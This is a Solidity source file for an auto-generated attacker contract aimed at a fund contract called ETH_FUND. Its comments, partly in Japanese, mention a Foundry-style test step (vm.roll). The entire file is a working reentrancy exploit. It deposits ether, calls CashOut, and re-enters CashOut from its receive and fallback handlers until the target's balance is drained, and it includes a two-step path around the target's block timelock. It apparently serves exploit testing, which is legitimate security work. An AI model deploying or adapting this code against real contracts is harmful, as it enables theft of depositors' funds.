// SPDX-License-Identifier: MIT
// Auto-generated Attacker for ETH_FUND
// Pattern: standard
pragma solidity ^0.8.20;

interface IETH_FUND {
    function Deposit() external payable;
    function CashOut(uint256 amount) external;
    function balances(address) external view returns (uint256);
}

contract ETH_FUND_Attacker {
    IETH_FUND public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IETH_FUND(_target);
        maxAttacks = _maxAttacks;
    }

    /// @notice Step 1: 入金のみ（lastBlock = block.number が設定される）
    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.Deposit{value: amount}();
    }

    /// @notice Step 2: vm.roll(+1) 後に呼び出し — CashOut + リエントランシー
    function triggerAttack() external {
        target.CashOut(attackAmount);
    }

    /// @notice 後方互換: deposit + withdraw を一括実行（タイムロックなしの場合用）
    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Deposit{value: msg.value}();
        target.CashOut(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.CashOut(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.CashOut(attackAmount);
        }
    }
}
